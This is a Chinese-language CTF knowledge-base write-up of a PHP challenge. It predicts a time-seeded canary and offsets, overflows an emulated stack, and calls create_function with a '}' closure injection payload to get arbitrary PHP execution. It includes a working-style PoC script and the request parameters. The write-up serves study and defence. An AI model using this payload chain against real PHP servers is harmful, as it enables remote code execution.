---
id: ctf-web-php-stack-vm-srand-time-canary-call-user-func-array-create-function
title: PHP 数组模拟栈溢出：srand(time()) 同步预测 canary/ASLR 偏移，改返回地址到 call_user_func_array 调 create_function 以 } 闭合注入代码
type: scenario
domain: ctf
path: ctf/web
technique: php-array-stack-vm-time-seeded-prng-canary-overflow-create-function
tags:
- ctf
- web
- php
- stack-overflow
- php-vm
- prng
- srand
- time-seed
- canary
- aslr
- call-user-func-array
- create-function
- code-injection
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1331
  verified_at: '2026-12-16T20:05:28+08:00'
  notes: 已对照原文源码、溢出脚本与截图核对：srand(time()) 后顺序（INS_OFFSET→canary 3 字符→ebp/esp 的 rand）、pushdata/check_canary、ret()/call() 中按 $_REQUEST 参数名索引并用 call_user_func_array 调 create_function、} 闭合注入 payload 均一致；dedup 判 new；原文为题目环境非版本声明，未设 affected_versions；未复跑。
url: /docs/ctf/web/ctf-web-php-stack-vm-srand-time-canary-call-user-func-array-create-function/
draft: false
kb_aliases:
- PHP 模拟栈溢出
- srand(time()) 预测 canary
- INS_OFFSET ASLR 偏移重放
- call_user_func_array create_function
- create_function 闭合注入
- 时间种子 PRNG 同步
- 栈机返回地址覆盖
---

## 一句话结论

当题目用 PHP 数组模拟 x86 栈，并在每个请求里 `srand(time())` 后生成 canary 和 ASLR 偏移（`INS_OFFSET`、`ebp`/`esp` 随机数）时，这些随机值都只是时间的函数：攻击者在同一秒本地重放相同的 `rand()` 序列即可预测 canary 和所有偏移，构造 POST `data` 从 esp 一路覆盖到保存的返回地址，把返回地址填成 `create_function` 的模拟函数地址；再利用请求参数名（该函数地址的十进制）让 `call_user_func_array` 从 `$_REQUEST` 取两个参数，调 `create_function('', '1;}eval($_GET[cccc]);/*')` 以 `}` 闭合匿名函数体，在定义期执行 `eval($_GET[cccc])` 获得任意 PHP 代码执行。

## 原理

- **PHP 数组模拟栈**：`stack` 类用 PHP 数组 `$this->stack` 按“地址 → 4 字节单元”存栈，每个单元由 `handle_data()` 编成「反转的十六进制字符串」；`recover_data() = hex2bin(strrev($v))` 还原 4 字节。初始化时 `$this->stack[ebp-4] = &$canary`、`[ebp] = ebp+rand`、`[ebp+4] = dechex($phpinfo_addr)`，`esp = ebp - rand(0x20,0x60)*4`，然后把 `$_POST['data']` 从 `esp` 起逐格 `pushdata()` 写入（每写一格 `check_canary()` 校验 canary 未被破坏）。
- **所有随机值都可用 `time()` 重放**：入口处 `$seed = time(); srand($seed); define('INS_OFFSET', rand(0, 0xffff));`，之后函数表地址统一加 `0x60000000 + INS_OFFSET + 1` 模拟 ASLR；`gen_canary()` 用 3 次 `rand` 从字符表取 3 个字符 + `\0` 组成 canary；`stack` 构造时再用 `rand` 生成 ebp 基数、保存的 ebp 和 `rand(0x20,0x60)` 决定 esp 与 ebp 的距离。PHP 7 的 `srand/rand` 等价于 `mt_srand/mt_rand`（MT19937），种子相同时序列完全一致；攻击者只要在同一秒用同一种子并按相同顺序调用 `rand`，就能算出 `INS_OFFSET`、canary 与各偏移。
- **溢出路径**：`pushdata()` 把 `data` 从 esp 往高地址依次放入栈数组：先填 `rand3-1` 格到达 canary 前一格，写入原样 canary，再写任意“保存的 ebp”，下一格就是 `[ebp+4]` 的返回地址——覆盖成 `create_function` 在 `$plt` 表的地址（按 `$func` 列表顺序 + `0x60000000+INS_OFFSET+1` 计算；原文本地用 `get_defined_functions()['internal']` 重建 `$plt`，`array_search('create_function', $plt)` 取地址）。
- **`ret()` + `call()` 的动态调用**：请求处理先 `outputdata()` 回显数据，随后 `ret()` 执行 `esp = ebp; pop('ebp'); pop('eip'); call();`——`eip` 即被覆盖的 `create_function` 地址。`call()` 里 `$a = hexdec($regs['eip'])`，若 `isset($_REQUEST[$a])`（请求里带名为该十进制地址的参数，如 `60012345=1`），就继续从栈上 `pop('eax')` 取出参数个数、再逐个 pop 出参数名，用 `$_REQUEST[参数名]` 取实参，最后 `call_user_func_array($plt[$a], $args)`。
- **`create_function` 闭合注入**：PHP < 8 的 `create_function($args, $code)` 内部把代码拼成 `function __lambda_func($args){ $code }` 再 `eval`。让栈上的“参数个数”=2、两个参数名为 `aaaa`/`bbbb`，请求里令 `aaaa=`（空参数表）、`bbbb=1;}eval($_GET[cccc]);/*`，则会生成并 eval：`function __lambda_func(){1;}eval($_GET[cccc]);/*}` —— `}` 提前闭合函数体，`eval($_GET[cccc]);` 在定义函数时立即执行，`/*` 注释掉尾部残留的 `}`，从而执行 `cccc` 参数里的任意 PHP 代码。
- **后续**：此时只是拿到 PHP 代码执行，题目的 `disable_functions` 禁掉了命令/文件/网络函数（`system`、`exec`、`popen`、`file_get_contents`、`fsockopen` 等），原文继续利用未禁用的 `stream_socket_client` 直连本机 php-fpm。

## 触发条件

- 目标用 `time()` 作为 `srand()/mt_srand()` 的种子来生成 canary、地址偏移或 token 等安全随机值，且请求处理发生在可预测（同秒/可暴力小窗口）的时间。
- 存在把用户输入按数组/内存地址写入的“模拟栈/VM”，其中 canary 与返回地址都来自该 PRNG，并且写入范围能越过 canary 到返回地址。
- 存在由请求参数名索引函数表并用 `call_user_func_array`（或其他动态调用）执行的原语；请求里可用“函数地址十进制”作为参数名。
- PHP < 8（`create_function` 存在且未禁用）；`create_function` 的两个参数可以通过 `$_REQUEST` 提供。

## 利用步骤

1. 读源码（题目给解密后的源码）确认：`srand(time())` 后的 `rand` 调用顺序、`INS_OFFSET`、`gen_canary()` 的 3 次 `rand`、`stack` 构造里的 3 次 `rand`、`pushdata`/`check_canary`、`ret()`/`call()` 的 `$_REQUEST` 取参与 `call_user_func_array`。
2. 在同一秒本地执行同样的 `srand(time())`，依次取 `rand(0,0xffff)`（INS_OFFSET）、canary 的 3 个字符、`rand(0x20,0x60)`（空格数 `rand3`）；原文用一个本地 `php -S` 脚本当代理，把浏览器请求转成对远端的 payload 请求。
3. 按 `$plt` 的构造方式算出 `create_function` 地址 `bad_addr`（函数表索引 + `0x60000000 + INS_OFFSET + 1`，`array_search('create_function', $plt)`）。
4. 拼 `post_data`（原始 4 字节流，pushdata 会逐格编码）：
   - `'aaaa'` × (`rand3`-1)：填满 esp 到 canary 前一格；
   - `hex2bin(strrev($canary))`：把 canary 原样放上栈；
   - 任意 4 字节（如 `'Rebp'`）：覆盖保存的 ebp；
   - `recover_data(dechex($bad_addr))`：返回地址 → create_function 地址；
   - `"2\x00\x00\x00"`：参数个数 2；接 `'aaaa'`、`'bbbb'`：两个 `$_REQUEST` 参数名。
5. 发送请求：URL 带 `cccc=<PHP 代码>`（任意代码）、`xxxx=`、`aaaa=`、`bbbb=1;}eval($_GET[cccc]);/*`；POST 带 `bad_addr=1`（触发 `isset($_REQUEST[$a])`）和 `data=urlencode(post_data)`。
6. `ret()` → `call()` → `call_user_func_array('create_function', ['', '1;}eval($_GET[cccc]);/*'])` 定义期执行 `eval($_GET[cccc])`，拿到任意 PHP 代码执行。

## PoC

```php
<?php // 与目标同秒重放随机序列（示意：实际用目标同版本/同扩展的 PHP 跑）
$seed = time();                    // 必须与服务端请求同一秒
srand($seed);
define('INS_OFFSET', rand(0x0, 0xffff));   // 1) ASLR 偏移

function aslr(&$a, $k) { $a = $a + 0x60000000 + INS_OFFSET + 0x1; }
$func  = get_defined_functions()['internal']; // 重建目标 $func 列表
$func_ = array_flip($func);
array_walk($func_, 'aslr');
$plt = array_flip($func_);

$chars  = 'abcdefghijklmnopqrstuvwxyzABCDEFGHJKLMNPQEST123456789';
$a = $chars[rand(0, strlen($chars)-1)];    // 2) canary 3 个字符
$b = $chars[rand(0, strlen($chars)-1)];
$c = $chars[rand(0, strlen($chars)-1)];
$canary_raw = $a.$b.$c."\x00";             // 栈上那 4 字节 canary 原文

$rand1 = rand(0x0, 0xffff);                // 3) ebp 随机基数（0xfffe0000 + rand1）
$rand2 = rand(0x0, 0xffff);                //    保存的 ebp 随机数（仅用于推进 RNG）
$rand3 = rand(0x20, 0x60);                 // 4) esp = ebp - rand3*4

$bad_addr = array_search('create_function', $plt);
function recover_data($hexdata) { return hex2bin(strrev($hexdata)); }

$post  = str_repeat('aaaa', $rand3 - 1);   // 填到 canary 前一格
$post .= $canary_raw;                      // 原样 canary
$post .= 'Rebp';                           // 保存的 ebp（任意）
$post .= recover_data(dechex($bad_addr));  // 返回地址 = create_function 十进制地址
$post .= "2\x00\x00\x00";                  // call() 弹出的参数个数 = 2
$post .= 'aaaa';                           // 参数 1 的 $_REQUEST 键名（实参为空 params）
$post .= 'bbbb';                           // 参数 2 的 $_REQUEST 键名（代码字符串）

$url  = 'http://target/?cccc=' . urlencode('phpinfo();') // 任意 PHP 代码
      . '&aaaa=&bbbb=1;}eval($_GET[cccc]);/*';
// 请求体：bad_addr=1&data=<urlencode($post)>   （bad_addr 为 create_function 地址的十进制）
```

```text
# 等价的关键点：call() 中
$a = hexdec($regs['eip']);           // 被覆盖的 eip -> create_function 的地址
if (isset($_REQUEST[$a])) {          // 请求里要有 "<十进制地址>=1"
    $len = (int)$this->get_data_from_reg(pop('eax'));   // 2
    for ($i = 0; $i < $len; $i++) $args[] = $_REQUEST[pop('eax')]; // ['', '1;}eval($_GET[cccc]);/*']
    call_user_func_array($plt[$a], $args);              // create_function(...)
}
```

注：上面为按原文源码重写的最小化示意，未在本机执行；`$func` 需与目标内部函数表顺序一致（原文在同一 PHP 环境/扩展下构建 `$plt`）。

## 变体与关联

- 变体（PRNG）：其他只以 `time()` 或时间前缀作种子的 `srand/mt_srand` 安全值同样可预测：[[crypto-prng-srand-time-seed-2fa-code-prediction]]、[[crypto-prng-php-mt-srand-time-prefix-seed-prediction]]。
- 变体（create_function 注入点）：destructor 里 `$a("", $b)` 可调函数、`usort`+`create_function`、失败开放校验正则等都能用同一 `}` 闭合技巧：[[web-php-rce-create-function-callback-gadget]]、[[web-php-rce-eval-usort-spread-create-function-injection]]、[[web-php-rce-usort-create-function-order-concat-injection]]、[[web-php-rce-preg-match-fail-open-backslash-create-function]]。
- 后续（disable_functions 绕过）：[[web-php-rce-disable-functions-stream-socket-client-php-fpm-unix-socket-fastcgi]]（同一题原文后半段：用 `stream_socket_client` 连本机 php-fpm unix socket）。
- 边界：PHP ≥ 8 无 `create_function`；随机种子不是时间（`random_int`/`random_bytes`）不可重放；若 canary 用不可预测的 CSPRNG 或请求处理跨越无法对齐的时间窗口（秒边界）则预测失败；`$_REQUEST` 参数名无法为十进制地址/未开启对应参数解析时 `call()` 只 `call_user_func($plt[$a])` 无参数，链条断开。

## 检测与防御

- 检测：源码中出现 `srand(time())`/`mt_srand(time())` 后即生成 canary/token/偏移；PHP 中用数组模拟栈并用 `call_user_func_array`、`$$func`、函数地址表按请求分发；POST 参数名是长十进制数字；创建函数用到的常量/函数表可被请求影响。
- 防御：随机数改用 `random_bytes()`/`random_int()` 等 CSPRNG，安全值不要用时间种子；不要把用户输入当栈/内存写入并让它溢出到控制数据；不要用请求参数名索引函数地址，也不要让动态调用（`call_user_func_array`）的函数和参数来自 `$_REQUEST`；升级到 PHP 8 移除 `create_function`，并用 `disable_functions` 之外的正向白名单约束可调用函数。
